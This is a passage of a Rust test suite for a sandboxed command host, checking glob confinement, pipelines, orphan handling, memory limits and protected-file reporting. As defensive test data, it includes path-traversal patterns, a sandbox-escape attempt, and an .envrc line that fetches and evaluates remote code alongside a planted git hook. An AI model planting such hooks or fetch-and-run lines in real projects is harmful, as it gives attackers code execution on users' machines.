    assert_eq!(names(&glob(&mut h, &r, "src/[ab].rs")), ["src/a.rs", "src/b.rs"]);
    assert_eq!(names(&glob(&mut h, &r, "src/[!a].rs")), ["src/b.rs"]);
    assert_eq!(names(&glob(&mut h, &r, "nothing/**")), Vec::<&str>::new());
    // relative to the cwd given, not to the root
    assert_eq!(names(&glob(&mut h, &r.join("src"), "x/*")), ["x/c.rs", "x/d.txt"]);
    h.close();
}

#[test]
fn glob_never_enters_a_symlink_that_leaves_the_root() {
    let (_d, r) = root();
    let (_o, outside) = root();
    write_tree(&outside, &["leak.txt", "deep/leak2.txt"]);
    write_tree(&r, &["real/ok.txt"]);
    std::os::unix::fs::symlink(&outside, r.join("link")).unwrap();
    let mut h = Host::start();
    h.ok("configure", json!({ "roots": [r] }));
    let v = glob(&mut h, &r, "**/*");
    assert_eq!(names(&v), ["link", "real", "real/ok.txt"], "the link may match by name, nothing beneath it");
    assert_eq!(names(&glob(&mut h, &r, "link/*")), Vec::<&str>::new());
    assert_eq!(names(&glob(&mut h, &r, "link/**/*.txt")), Vec::<&str>::new());
    // a cwd that is the link resolves outside the root and is refused
    let e = h.call("glob", json!({ "cwd": r.join("link"), "pattern": "*" })).unwrap_err();
    assert_eq!(e.0, "CwdOutsideRoots");
    h.close();
}

#[test]
fn glob_refuses_what_could_leave_the_directory() {
    let (_d, r) = root();
    let (_o, outside) = root();
    let mut h = Host::start();
    h.ok("configure", json!({ "roots": [r] }));
    for bad in ["../*", "a/../../b", "/etc/*", "./a", "a/./b", "a//b", "a/", "", "a\0b", &"x".repeat(4097)] {
        let e = h.call("glob", json!({ "cwd": r, "pattern": bad })).unwrap_err();
        assert_eq!(e.0, "BadRequest", "{bad:?}");
    }
    for bad in [json!({ "cwd": r }), json!({ "cwd": r, "pattern": 7 }), json!({ "pattern": "*" })] {
        assert_eq!(h.call("glob", bad).unwrap_err().0, "BadRequest");
    }
    assert_eq!(h.call("glob", json!({ "cwd": "relative", "pattern": "*" })).unwrap_err().0, "BadRequest");
    for cwd in [outside.clone(), PathBuf::from("/"), r.join("missing"), r.join("..")] {
        let e = h.call("glob", json!({ "cwd": cwd, "pattern": "*" })).unwrap_err();
        assert_eq!(e.0, "CwdOutsideRoots", "{}", cwd.display());
    }
    h.close();
}

#[test]
fn glob_truncates_at_the_limit_and_clamps_it() {
    let (_d, r) = root();
    for i in 0..30 {
        std::fs::write(r.join(format!("f{i:02}")), "").unwrap();
    }
    let mut h = Host::start();
    h.ok("configure", json!({ "roots": [r] }));
    let v = h.ok("glob", json!({ "cwd": r, "pattern": "f*", "limit": 10 }));
    assert_eq!((v["matches"].as_array().unwrap().len(), &v["truncated"]), (10, &json!(true)));
    let v = h.ok("glob", json!({ "cwd": r, "pattern": "f*", "limit": 30 }));
    assert_eq!((v["matches"].as_array().unwrap().len(), &v["truncated"]), (30, &json!(false)));
    let v = h.ok("glob", json!({ "cwd": r, "pattern": "f*", "limit": 0 }));
    assert_eq!(v["matches"].as_array().unwrap().len(), 1, "the minimum is 1");
    assert_eq!(v["truncated"], true);
    let v = h.ok("glob", json!({ "cwd": r, "pattern": "f*", "limit": 10_000_000_000u64 }));
    assert_eq!(v["matches"].as_array().unwrap().len(), 30, "a huge limit is clamped, not refused");
    h.close();
}

#[test]
fn glob_stops_at_the_entry_cap() {
    let (_d, r) = root();
    for i in 0..20_050 {
        std::fs::write(r.join(format!("f{i}")), "").unwrap();
    }
    let mut h = Host::start();
    h.ok("configure", json!({ "roots": [r] }));
    let v = h.ok("glob", json!({ "cwd": r, "pattern": "nomatch*", "limit": 100_000 }));
    assert_eq!(v["truncated"], true, "past 20000 directory entries");
    h.close();
}

#[test]
fn glob_skips_git_and_keeps_hidden_names_for_patterns_that_ask() {
    let (_d, r) = root();
    write_tree(&r, &[".git/config", "sub/.git/config", ".env", ".hidden/x", "visible", "sub/.rc", "sub/vis"]);
    let mut h = Host::start();
    h.ok("configure", json!({ "roots": [r] }));
    assert_eq!(names(&glob(&mut h, &r, "*")), ["sub", "visible"], "dotfiles are not in *");
    assert_eq!(names(&glob(&mut h, &r, ".*")), [".env", ".hidden"], "but .* has them, and not .git");
    assert_eq!(names(&glob(&mut h, &r, "**/*")), ["sub", "sub/vis", "visible"]);
    assert_eq!(names(&glob(&mut h, &r, "**/.*")), [".env", ".hidden", "sub/.rc"]);
    assert_eq!(names(&glob(&mut h, &r, ".git/*")), Vec::<&str>::new());
    assert_eq!(names(&glob(&mut h, &r, "sub/.git")), Vec::<&str>::new());
    h.close();
}

// --- pipe: stages joined by OS pipes ---

/// Spawns each argv in `cwd` and returns the facts' ids.
fn spawn_all(h: &mut Host, cwd: &Path, stages: &[&[&str]]) -> Vec<String> {
    stages
        .iter()
        .map(|argv| {
            h.ok("spawn", json!({ "argv": argv, "cwd": cwd, "timeoutMs": 20_000 }))["id"].as_str().unwrap().into()
        })
        .collect()
}

#[test]
fn a_pipeline_joins_its_stages_and_holds_only_the_last_stdout() {
    let (_d, r) = root();
    let mut h = Host::start();
    h.ok("configure", json!({ "roots": [r] }));
    let ids = spawn_all(&mut h, &r, &[&["sh", "-c", "printf 'b\\na\\nb\\n'"], &["sort"], &["uniq"]]);
    let v = h.ok("pipe", json!({ "ids": ids }));
    assert_eq!(v["ids"], json!(ids));
    let pids = v["pids"].as_array().unwrap();
    assert_eq!(pids.len(), 3);
    assert!(pids.iter().all(|p| p.as_u64().unwrap() > 0));
    assert!(h.events.is_empty(), "the answer came before any done");
    let dones: Vec<Value> = ids.iter().map(|id| h.done(id)).collect();
    for (i, d) in dones.iter().enumerate() {
        assert_eq!(d["code"], 0, "stage {i}: {d}");
        assert_eq!(d["ok"], true);
        assert!(d["stderr"]["ptr"].is_string(), "every stage's stderr is held: {d}");
        if i < 2 {
            assert_eq!(d["stdout"], json!({ "piped": true }), "stage {i}");
        }
    }
    assert_eq!(text(&h.read_all(&dones[2]["stdout"])), "a\nb\n");
    // started once: the ids are consumed
    assert_eq!(h.call("start", json!({ "id": ids[0] })).unwrap_err().0, "UnknownId");
    h.close();
}

#[test]
fn a_reader_that_exits_early_ends_the_pipeline() {
    let (_d, r) = root();
    let mut h = Host::start();
    h.ok("configure", json!({ "roots": [r] }));
    let ids = spawn_all(&mut h, &r, &[&["yes"], &["head", "-n1"]]);
    h.ok("pipe", json!({ "ids": ids }));
    let last = h.done(&ids[1]);
    assert_eq!(last["code"], 0, "{last}");
    assert_eq!(text(&h.read_all(&last["stdout"])), "y\n");
    let first = h.done(&ids[0]);
    assert_eq!(first["timedOut"], false, "the producer died of the closed pipe, not of its time limit: {first}");
    assert_eq!(first["cancelled"], false);
    assert_ne!(first["ok"], true, "{first}");
    assert!(first["durationMs"].as_u64().unwrap() < 15_000, "{first}");
    h.close();
}

#[test]
fn cancelling_one_stage_leaves_the_others_to_end_on_their_own() {
    let (_d, r) = root();
    let mut h = Host::start();
    h.ok("configure", json!({ "roots": [r] }));
    let ids = spawn_all(&mut h, &r, &[&["sleep", "30"], &["cat"]]);
    h.ok("pipe", json!({ "ids": ids }));
    std::thread::sleep(Duration::from_millis(200));
    assert_eq!(h.ok("cancel", json!({ "id": ids[0] })), json!({ "signalled": true }));
    let first = h.done(&ids[0]);
    assert_eq!(first["cancelled"], true);
    let last = h.done(&ids[1]);
    assert_eq!((&last["cancelled"], &last["code"]), (&json!(false), &json!(0)), "cat saw end of input: {last}");
    h.close();
}

#[test]
fn a_bad_id_starts_nothing_and_consumes_nothing() {
    let (_d, r) = root();
    let mut h = Host::start();
    h.ok("configure", json!({ "roots": [r] }));
    let ids = spawn_all(&mut h, &r, &[&["touch", "marker"], &["cat"]]);
    let e = h.call("pipe", json!({ "ids": [ids[0], "c999", ids[1]] })).unwrap_err();
    assert_eq!(e.0, "UnknownId");
    assert!(e.1.contains("c999"), "names the first bad id: {}", e.1);
    std::thread::sleep(Duration::from_millis(300));
    assert!(!r.join("marker").exists(), "nothing started");
    // an id used twice, too few, too many, the wrong shape
    for bad in [json!([ids[0], ids[0]]), json!([ids[0]]), json!([]), json!("c1,c2"), json!([1, 2]), json!(null)] {
        assert_eq!(h.call("pipe", json!({ "ids": bad })).unwrap_err().0, "BadRequest", "{bad}");
    }
    let many: Vec<String> = (0..17).map(|i| format!("c{i}")).collect();
    assert_eq!(h.call("pipe", json!({ "ids": many })).unwrap_err().0, "BadRequest");
    assert_eq!(h.call("pipe", json!({})).unwrap_err().0, "BadRequest");
    // both ids are still pending and run alone
    h.ok("start", json!({ "id": ids[0] }));
    assert_eq!(h.done(&ids[0])["code"], 0);
    assert!(r.join("marker").exists());
    h.ok("start", json!({ "id": ids[1] }));
    h.done(&ids[1]);
    // a discarded id is no longer pending either
    let again = spawn_all(&mut h, &r, &[&["true"], &["true"]]);
    h.ok("discard", json!({ "id": again[1] }));
    assert_eq!(h.call("pipe", json!({ "ids": again })).unwrap_err().0, "UnknownId");
    h.close();
}

#[test]
fn a_stage_that_fails_to_start_ends_the_ones_before_it() {
    let (_d, r) = root();
    let gone = r.join("gone");
    std::fs::copy("/bin/cat", &gone).unwrap();
    let mut h = Host::start();
    h.ok("configure", json!({ "roots": [r], "sandbox": false }));
    let ids = spawn_all(&mut h, &r, &[&["sh", "-c", "sleep 2; touch late"], &["./gone"]]);
    std::fs::remove_file(&gone).unwrap();
    let e = h.call("pipe", json!({ "ids": ids })).unwrap_err();
    assert_eq!(e.0, "SpawnFailed", "{e:?}");
    std::thread::sleep(Duration::from_millis(2500));
    assert!(!r.join("late").exists(), "the first stage was killed");
    h.ok("hello", json!({}));
    assert!(h.events.is_empty(), "no done events for a pipe that did not start: {:?}", h.events);
    // and the ids are gone
    assert_eq!(h.call("start", json!({ "id": ids[0] })).unwrap_err().0, "UnknownId");
    h.close();
}

#[test]
fn a_sandboxed_pipeline_still_cannot_write_outside_the_roots() {
    let (_d, r) = root();
    let (_o, outside) = root();
    let mut h = Host::start();
    if !h.sandbox_available() {
        return h.close();
    }
    let c = h.ok("configure", json!({ "roots": [r] }));
    assert_eq!(c["sandboxed"], true);
    let evil = format!("cat >/dev/null; touch '{}'", outside.join("pwned").display());
    let ids = spawn_all(&mut h, &r, &[&["echo", "hi"], &["sh", "-c", &evil], &["sh", "-c", "cat; touch inside"]]);
    h.ok("pipe", json!({ "ids": ids }));
    let dones: Vec<Value> = ids.iter().map(|id| h.done(id)).collect();
    assert_ne!(dones[1]["code"], 0, "{}", dones[1]);
    assert!(!outside.join("pwned").exists(), "a write outside the roots got through a pipeline");
    assert_eq!(dones[2]["code"], 0, "{}", text(&h.read_all(&dones[2]["stderr"])));
    assert!(r.join("inside").exists(), "writes inside the roots still work");
    h.close();
}

// --- owners: every call has one, and dies with it by default ---

/// Waits up to `ms` for `p` to exist.
fn appears(p: &Path, ms: u64) -> bool {
    let end = std::time::Instant::now() + Duration::from_millis(ms);
    while std::time::Instant::now() < end {
        if p.exists() {
            return true;
        }
        std::thread::sleep(Duration::from_millis(50));
    }
    p.exists()
}

/// A call that writes `started` at once and `late` after `secs`, unless it is killed first.
fn marker_call(h: &mut Host, r: &Path, secs: u32, extra: Value) -> String {
    let mut args = json!({ "argv": ["sh", "-c", format!("touch started; sleep {secs}; touch late")], "cwd": r });
    args.as_object_mut().unwrap().extend(extra.as_object().unwrap().clone());
    let f = h.ok("spawn", args);
    let id = f["id"].as_str().unwrap().to_string();
    h.ok("start", json!({ "id": id }));
    assert!(appears(&r.join("started"), 5000));
    id
}

#[test]
fn the_owner_is_echoed_in_the_facts_and_listed_while_the_call_runs() {
    let (_d, r) = root();
    let mut h = Host::start();
    let c = h.ok("configure", json!({ "roots": [r] }));
    assert_eq!(c["onOwnerLoss"], json!({ "policy": "kill" }), "{c}");
    let owner = json!({ "session": "s1", "run": "r1", "step": 3 });
    let f = h.ok("spawn", json!({ "argv": ["sleep", "30"], "cwd": r, "owner": owner }));
    assert_eq!(f["owner"], owner);
    let id = f["id"].as_str().unwrap().to_string();
    h.ok("start", json!({ "id": id }));
    let st = h.ok("status", json!({}));
    let row = st["running"].as_array().unwrap().iter().find(|c| c["id"] == json!(id)).cloned().expect("listed");
    assert_eq!(row["owner"], owner);
    assert_eq!(row["onOwnerLoss"]["policy"], "kill");
    h.ok("cancel", json!({ "id": id }));
    h.done(&id);
    assert_eq!(h.ok("status", json!({}))["running"], json!([]));
    h.close();
}

#[test]
fn an_owner_that_is_not_a_small_object_is_refused() {
    let (_d, r) = root();
    let mut h = Host::start();
    h.ok("configure", json!({ "roots": [r] }));
    for bad in [json!("r1"), json!({ "run": "x".repeat(2000) })] {
        let e = h.call("spawn", json!({ "argv": ["true"], "cwd": r, "owner": bad })).unwrap_err();
        assert_eq!(e.0, "BadRequest");
    }
    let e = h.call("spawn", json!({ "argv": ["true"], "cwd": r, "onOwnerLoss": "detach" })).unwrap_err();
    assert_eq!(e.0, "BadRequest");
    h.close();
}

#[test]
fn a_sleeper_dies_with_its_port() {
    let (_d, r) = root();
    let mut h = Host::start();
    h.ok("configure", json!({ "roots": [r] }));
    marker_call(&mut h, &r, 2, json!({}));
    h.close();
    std::thread::sleep(Duration::from_millis(3000));
    assert!(!r.join("late").exists(), "the call outlived its port");
}

#[test]
fn a_host_killed_outright_still_takes_its_calls_with_it() {
    let (_d, r) = root();
    let mut h = Host::start();
    h.ok("configure", json!({ "roots": [r] }));
    marker_call(&mut h, &r, 2, json!({}));
    // What Jetsam or the OOM killer does: no EOF, no cleanup; the host's warden is all that is left.
    h.child.kill().unwrap();
    h.child.wait().unwrap();
    std::thread::sleep(Duration::from_millis(3000));
    assert!(!r.join("late").exists(), "the call outlived its killed host");
}

#[test]
fn an_orphan_keeps_its_temp_directory_until_it_ends() {
    // guards: the warden's removal; no other host runs here.
    let (_d, r) = root();
    let state = tempfile::tempdir().unwrap();
    let mut h = Host::start_in(&state.path().join("owners"), &[]);
    h.ok("configure", json!({ "roots": [r] }));
    let orphan = json!({ "onOwnerLoss": "orphan", "orphanTimeoutMs": 60_000 });
    let mut begin = |script: &str, extra: &Value| {
        let mut a = json!({ "argv": ["sh", "-c", script], "cwd": r });
        a.as_object_mut().unwrap().extend(extra.as_object().unwrap().clone());
        let f = h.ok("spawn", a);
        h.ok("start", json!({ "id": f["id"] }));
    };
    let script = |n: u32, until: &str| {
        format!("echo $TMPDIR > w{n}; mv w{n} at{n}; {until}; echo x > $TMPDIR/f && cat $TMPDIR/f > kept{n}")
    };
    begin(&script(1, "until [ -e end1 ]; do sleep 0.05; done"), &orphan);
    begin(&script(2, "until [ -e end2 ]; do sleep 0.05; done"), &orphan);
    begin(&script(3, "sleep 30"), &json!({}));
    let at = |n: u32| {
        assert!(appears(&r.join(format!("at{n}")), 5000));
        PathBuf::from(std::fs::read_to_string(r.join(format!("at{n}"))).unwrap().trim())
    };
    let (one, two, killed) = (at(1), at(2), at(3));
    let session = one.parent().unwrap().parent().unwrap().to_path_buf();
    h.close();
    let goes = |p: &Path| {
        (0..100).any(|_| {
            !p.exists() || {
                std::thread::sleep(Duration::from_millis(50));
                false
            }
        })
    };
    assert!(one.is_dir() && two.is_dir() && !killed.exists(), "an orphan's alone is left");
    assert_eq!(std::fs::read_dir(session.join("out")).unwrap().count(), 0, "no held output is left");
    std::fs::write(r.join("end1"), "").unwrap();
    assert!(goes(&one), "it goes with its orphan");
    assert_eq!(std::fs::read_to_string(r.join("kept1")).unwrap(), "x\n", "the orphan wrote in it with its host gone");
    assert!(two.is_dir(), "the other orphan still runs");
    std::fs::write(r.join("end2"), "").unwrap();
    assert!(goes(&session), "the session's directory goes with the last one");
    assert_eq!(std::fs::read_to_string(r.join("kept2")).unwrap(), "x\n");
}

#[test]
fn an_orphans_temp_directory_goes_at_the_next_hosts_start_or_status() {
    for by_status in [false, true] {
        let (_d, r) = root();
        let state = tempfile::tempdir().unwrap();
        let dir = state.path().join("owners");
        let mut h = Host::start_in(&dir, &[]);
        h.ok("configure", json!({ "roots": [r] }));
        let script = "echo $TMPDIR > w; mv w at; until [ -e end ]; do sleep 0.05; done; echo x > ended";
        let f = h.ok("spawn", json!({ "argv": ["sh", "-c", script], "cwd": r, "onOwnerLoss": "orphan" }));
        let pid = h.ok("start", json!({ "id": f["id"] }))["pid"].clone();
        assert!(appears(&r.join("at"), 5000));
        let tmp = PathBuf::from(std::fs::read_to_string(r.join("at")).unwrap().trim());
        // With its warden gone too, nothing but another host sees the orphan end.
        let ledger = format!("warden {}", dir.display());
        let found = Command::new("pgrep").args(["-f", &ledger]).output().unwrap();
        let wardens: Vec<String> = text(&found.stdout).lines().map(str::to_string).collect();
        assert_eq!(wardens.len(), 1, "{wardens:?}");
        assert!(Command::new("kill").args(["-KILL", &wardens[0]]).status().unwrap().success());
        h.close();
        let mut next = by_status.then(|| Host::start_in(&dir, &[]));
        if let Some(n) = &mut next {
            assert_eq!(n.ok("status", json!({}))["orphans"].as_array().map(Vec::len), Some(1));
        }
        assert!(tmp.is_dir(), "it still runs");
        std::fs::write(r.join("end"), "").unwrap();
        assert!(appears(&r.join("ended"), 5000));
        let group = i32::try_from(pid.as_i64().unwrap()).ok().and_then(rustix::process::Pid::from_raw).unwrap();
        let gone = || rustix::process::test_kill_process_group(group).is_err();
        assert!(
            (0..100).any(|_| gone() || {
                std::thread::sleep(Duration::from_millis(50));
                false
            }),
            "it ended"
        );
        assert!(tmp.is_dir(), "nobody has looked since");
        let mut next = next.unwrap_or_else(|| Host::start_in(&dir, &[]));
        next.ok(if by_status { "status" } else { "hello" }, json!({}));
        assert!(!tmp.exists(), "by status: {by_status}");
        next.close();
    }
}

#[test]
fn a_session_whose_only_orphan_is_a_registered_group_leaves_no_directory() {
    let base = tempfile::tempdir().unwrap();
    let sessions = || {
        let names = std::fs::read_dir(base.path()).unwrap().map(|e| e.unwrap().file_name().into_string().unwrap());
        names.filter(|n| n.starts_with("wmlhost-")).collect::<Vec<_>>()
    };
    let state = tempfile::tempdir().unwrap();
    let mut h = Host::start_in(&state.path().join("owners"), &[("TMPDIR", base.path().to_str().unwrap())]);
    let g = own_group("sleep 30");
    let orphan =
        json!({ "pgid": g.id(), "owner": { "session": "s" }, "onOwnerLoss": "orphan", "orphanTimeoutMs": 60_000 });
    h.ok("register", orphan);
    assert_eq!(sessions().len(), 1, "the session has its directory here: {:?}", sessions());
    h.close();
    assert_eq!(sessions(), Vec::<String>::new());
    kill_group(g);
}

#[test]
fn an_orphan_whose_host_goes_at_once_still_starts() {
    for round in 0..10 {
        let (_d, r) = root();
        let state = tempfile::tempdir().unwrap();
        let mut h = Host::start_in(&state.path().join("owners"), &[]);
        h.ok("configure", json!({ "roots": [r] }));
        let f = h.ok("spawn", json!({ "argv": ["touch", "started"], "cwd": r, "onOwnerLoss": "orphan" }));
        h.ok("start", json!({ "id": f["id"] }));
        h.close();
        assert!(appears(&r.join("started"), 5000), "round {round}");
    }
}

#[test]
fn an_orphan_outlives_its_port_is_listed_with_its_owner_and_dies_at_its_deadline() {
    let (_d, r) = root();
    let state = tempfile::tempdir().unwrap();
    let dir = state.path().join("owners");
    let mut h = Host::start_in(&dir, &[]);
    h.ok("configure", json!({ "roots": [r] }));
    let owner = json!({ "run": "r9" });
    marker_call(&mut h, &r, 1, json!({ "owner": owner, "onOwnerLoss": "orphan", "orphanTimeoutMs": 60_000 }));
    // A second call under the default policy dies with the port.
    let r2 = r.join("k");
    std::fs::create_dir(&r2).unwrap();
    marker_call(&mut h, &r2, 1, json!({}));
    h.close();

    let mut next = Host::start_in(&dir, &[]);
    let st = next.ok("status", json!({}));
    let orphans = st["orphans"].as_array().unwrap();
    assert_eq!(orphans.len(), 1, "{st}");
    assert_eq!(orphans[0]["owner"], owner);
    assert!(orphans[0]["deadlineMs"].as_u64().is_some());
    assert!(appears(&r.join("late"), 5000), "the orphan was killed before its deadline");
    std::thread::sleep(Duration::from_millis(1500));
    assert!(!r2.join("late").exists(), "the default policy kills");
    next.close();

    // A short deadline: the warden kills it once it passes.
    let mut h = Host::start_in(&dir, &[]);
    h.ok("configure", json!({ "roots": [r] }));
    std::fs::remove_file(r.join("late")).unwrap();
    // The first call's marker is still there: without removing it, marker_call returns before THIS call's shell has
    // started, and the port closes while the sandbox is still coming up.
    std::fs::remove_file(r.join("started")).unwrap();
    marker_call(&mut h, &r, 3, json!({ "onOwnerLoss": "orphan", "orphanTimeoutMs": 500 }));
    let t = std::time::Instant::now();
    h.close();
    let closed_in = t.elapsed();
    let ledgers = |d: &Path| -> Vec<(String, String)> {
        std::fs::read_dir(d).map_or(vec![], |rd| {
            rd.flatten()
                .map(|e| {
                    (
                        e.file_name().to_string_lossy().into_owned(),
                        std::fs::read_to_string(e.path()).unwrap_or_default(),
                    )
                })
                .collect()
        })
    };
    let at_close = ledgers(&dir);
    std::thread::sleep(Duration::from_millis(4000));
    if r.join("late").exists() {
        let ps = Command::new("ps").args(["-eo", "pid,ppid,pgid,sid,etime,args"]).output().map(|o| text(&o.stdout));
        panic!(
            "the orphan outlived its deadline\nhost exited {closed_in:?} after the port closed\nledgers at close: \
             {at_close:#?}\nledgers now: {:#?}\nps:\n{}",
            ledgers(&dir),
            ps.unwrap_or_default()
        );
    }
}

// --- the memory bound: physical footprint, enforced by the host ---

/// Allocates and touches 16 MiB every 20 ms until `total` MiB, then sleeps a little and exits 0.
fn allocator(total_mib: u32) -> Vec<String> {
    let py = format!(
        "import time\na=[]\nfor _ in range({}):\n    a.append(bytearray(b'x'*(16<<20)))\n    time.sleep(0.02)\ntime.sleep(0.3)",
        total_mib / 16
    );
    vec!["python3".into(), "-c".into(), py]
}

#[test]
fn a_call_past_its_memory_bound_is_killed_and_done_says_so() {
    let (_d, r) = root();
    let mut h = Host::start();
    h.sandbox_available();
    let c = h.ok("configure", json!({ "roots": [r] }));
    assert!(c["memoryBound"].as_u64().unwrap() >= 1 << 30, "{c}");
    let bound: u64 = 128 << 20;
    let (f, d) = h.run(json!({ "argv": allocator(1024), "cwd": r, "memoryBound": bound }));
    assert_eq!(f["memoryBound"], bound);
    assert_eq!(d["killed"], "oom", "{d}");
    assert_eq!(d["ok"], false);
    assert_eq!(d["signal"], "SIGKILL");
    assert_eq!(d["memoryBound"], bound);
    let peak = d["peakFootprint"].as_u64().unwrap();
    assert!(peak > bound && peak < 768 << 20, "killed soon after the bound: {peak}");
    h.close();
}

#[test]
fn a_call_under_its_bound_runs_and_reports_its_peak() {
    let (_d, r) = root();
    let mut h = Host::start();
    h.ok("configure", json!({ "roots": [r] }));
    let (_, d) = h.run(json!({ "argv": allocator(64), "cwd": r, "memoryBound": 512u64 << 20 }));
    assert_eq!(d["ok"], true, "{d}");
    assert_eq!(d["killed"], Value::Null);
    assert!(d["peakFootprint"].as_u64().unwrap() >= 48 << 20, "{d}");
    h.close();
}

#[test]
fn a_bound_is_clamped_to_the_persons_ceiling_and_a_floor() {
    let (_d, r) = root();
    let mut h = Host::start();
    h.ok("configure", json!({ "roots": [r], "memoryMax": 1u64 << 30, "memoryBound": 256u64 << 20 }));
    let f = h.ok("spawn", json!({ "argv": ["true"], "cwd": r, "memoryBound": 8u64 << 30 }));
    assert_eq!(f["memoryBound"], 1u64 << 30, "a call cannot raise past the ceiling");
    let f = h.ok("spawn", json!({ "argv": ["true"], "cwd": r, "memoryBound": 1 }));
    assert_eq!(f["memoryBound"], 16u64 << 20);
    let f = h.ok("spawn", json!({ "argv": ["true"], "cwd": r }));
    assert_eq!(f["memoryBound"], 256u64 << 20);
    h.close();
}

// --- the tripwire: what changed among the protected names during a call (`protectedChanged`) ---

/// The names `protectedChanged` lists, with what happened to each.
fn changes(v: &Value) -> Vec<(String, String)> {
    v.as_array()
        .unwrap_or_else(|| panic!("protectedChanged is a list: {v}"))
        .iter()
        .map(|c| (c["name"].as_str().unwrap().to_string(), c["change"].as_str().unwrap().to_string()))
        .collect()
}

#[test]
fn done_reports_an_empty_list_when_nothing_protected_changed() {
    let (_d, r) = root();
    let mut h = Host::start();
    h.ok("configure", json!({ "roots": [r] }));
    let (_, d) = h.run(json!({ "argv": ["sh", "-c", "echo x > README.md; mkdir -p target"], "cwd": r }));
    assert_eq!(d["protectedChanged"], json!([]), "present and empty, never absent: absent means an older host: {d}");
    h.close();
}

#[test]
fn done_reports_a_protected_change_made_during_the_call_by_anyone_and_never_reverts_it() {
    let (_d, r) = root();
    std::fs::create_dir_all(r.join(".git/hooks")).unwrap();
    let mut h = Host::start();
    h.ok("configure", json!({ "roots": [r] }));
    let id = marker_call(&mut h, &r, 1, json!({}));
    // Made by THIS process while the call runs: the tripwire reports what changed during the call, not by it.
    std::fs::write(r.join(".envrc"), "eval \"$(curl x)\"").unwrap();
    std::fs::write(r.join(".git/hooks/pre-push"), "#!/bin/sh\n").unwrap();
    let d = h.done(&id);
    assert_eq!(
        changes(&d["protectedChanged"]),
        vec![
            (".envrc".into(), "created".into()),
            (".git/hooks".into(), "modified".into()),
            (".git/hooks/pre-push".into(), "created".into()),
        ],
        "{d}"
    );
    assert_eq!(d["protectedChanged"][0]["root"], json!(r.to_string_lossy()));
    assert!(r.join(".envrc").exists() && r.join(".git/hooks/pre-push").exists(), "report-only: nothing is reverted");
    h.close();
}

#[test]
fn the_linux_floor_gap_is_reported_and_a_refused_write_reports_nothing() {
    let (_d, r) = root();
    let mut h = Host::start();
    if !h.sandbox_available() {
        return h.close();
    }
    h.ok("configure", json!({ "roots": [r] }));
    // No envelope: today's floor. The report matches what is on disk afterwards, on both OSes.
    let (_, d) = h.run(json!({ "argv": ["sh", "-c", "echo x > .envrc"], "cwd": r }));
    let reported = changes(&d["protectedChanged"]);
    if r.join(".envrc").exists() {
        assert_eq!(reported, vec![(".envrc".into(), "created".into())], "the floor's gap is reported: {d}");
    } else {
        assert_eq!(reported, vec![], "the sandbox refused the write, so nothing changed: {d}");
    }
    h.close();
}

#[test]
fn every_stage_of_a_pipe_reports_the_pipes_changes() {
    let (_d, r) = root();
    let mut h = Host::start();
    h.ok("configure", json!({ "roots": [r] }));
    let a = h.ok("spawn", json!({ "argv": ["sh", "-c", "touch started; sleep 1; echo a"], "cwd": r }))["id"]
        .as_str()
        .unwrap()
        .to_string();
    let b = h.ok("spawn", json!({ "argv": ["cat"], "cwd": r }))["id"].as_str().unwrap().to_string();
    h.ok("pipe", json!({ "ids": [a, b] }));
    assert!(appears(&r.join("started"), 5000));
    std::fs::write(r.join(".mcp.json"), "{}").unwrap();
    for id in [&a, &b] {
        let d = h.done(id);
        assert_eq!(changes(&d["protectedChanged"]), vec![(".mcp.json".into(), "created".into())], "{id}: {d}");
    }
    h.close();
}

#[test]
fn a_live_orphan_in_status_reports_what_changed_so_far() {
    let (_d, r) = root();
    let state = tempfile::tempdir().unwrap();
    let dir = state.path().join("owners");
    let mut h = Host::start_in(&dir, &[]);
    h.ok("configure", json!({ "roots": [r] }));
    marker_call(&mut h, &r, 3, json!({ "onOwnerLoss": "orphan", "orphanTimeoutMs": 60_000 }));
    h.close();
    std::fs::create_dir(r.join(".vscode")).unwrap();
    let mut next = Host::start_in(&dir, &[]);
    let st = next.ok("status", json!({}));
    let o = &st["orphans"][0];
    assert_eq!(changes(&o["protectedChanged"]), vec![(".vscode".into(), "created".into())], "{st}");
    // H13b: null with the reason, never absent (absent reads as an older host).
    assert_eq!(
        (o.get("diff"), o["diffReason"].as_str()),
        (Some(&Value::Null), Some("an orphaned call's diff is not reported"))
    );
    next.close();
}

// --- the ended record: a call nobody heard end, reported once to the next session ---

#[test]
fn an_orphan_killed_at_its_deadline_is_reported_once_to_the_next_session() {
    let (_d, r) = root();
    let state = tempfile::tempdir().unwrap();
    let dir = state.path().join("owners");
    let mut h = Host::start_in(&dir, &[]);
    h.ok("configure", json!({ "roots": [r] }));
    let owner = json!({ "run": "r7", "step": 2 });
    marker_call(&mut h, &r, 30, json!({ "owner": owner, "onOwnerLoss": "orphan", "orphanTimeoutMs": 1500 }));
    h.close();
    // After the port closed, with no session to ask `status`: the change K3b leaves unreported.
    std::fs::create_dir(r.join(".vscode")).unwrap();
    std::thread::sleep(Duration::from_millis(3500));

    let mut next = Host::start_in(&dir, &[]);
    let st = next.ok("status", json!({}));
    assert_eq!(st["orphans"], json!([]), "killed at its deadline: {st}");
    let ended = st["ended"].as_array().unwrap();
    assert_eq!(ended.len(), 1, "{st}");
    let e = &ended[0];
    assert_eq!((e["cause"].as_str(), e["killed"].as_bool()), (Some("deadline"), Some(true)), "{e}");
    assert_eq!(e["owner"], owner);
    assert!(e["deadlineMs"].as_u64().unwrap() <= e["endedMs"].as_u64().unwrap(), "{e}");
    assert_eq!(changes(&e["protectedChanged"]), vec![(".vscode".into(), "created".into())], "{e}");
    assert_eq!(
        (e.get("diff"), e["diffReason"].as_str()),
        (Some(&Value::Null), Some("an orphaned call's diff is not reported"))
    );
    let again = next.ok("status", json!({}));
    assert_eq!(again["ended"], json!([]), "returned once: {again}");
    next.close();
    let mut third = Host::start_in(&dir, &[]);
    assert_eq!(third.ok("status", json!({}))["ended"], json!([]), "and to no later session");
    third.close();
}

#[test]
fn a_call_killed_with_its_port_is_reported_to_the_next_session() {
    let (_d, r) = root();
    let state = tempfile::tempdir().unwrap();
    let dir = state.path().join("owners");
    let mut h = Host::start_in(&dir, &[]);
    h.ok("configure", json!({ "roots": [r] }));
    marker_call(&mut h, &r, 30, json!({ "owner": { "run": "r8" } }));
    // While the call runs (the sandbox may refuse the call itself this name): `done` would have reported it.
    std::fs::create_dir(r.join(".vscode")).unwrap();
    h.close();
    let mut next = Host::start_in(&dir, &[]);
    let st = next.ok("status", json!({}));
    let ended = st["ended"].as_array().unwrap();
    assert_eq!(ended.len(), 1, "{st}");
    assert_eq!(ended[0]["cause"], "owner-lost", "{st}");
    assert_eq!(ended[0]["deadlineMs"], json!(null));
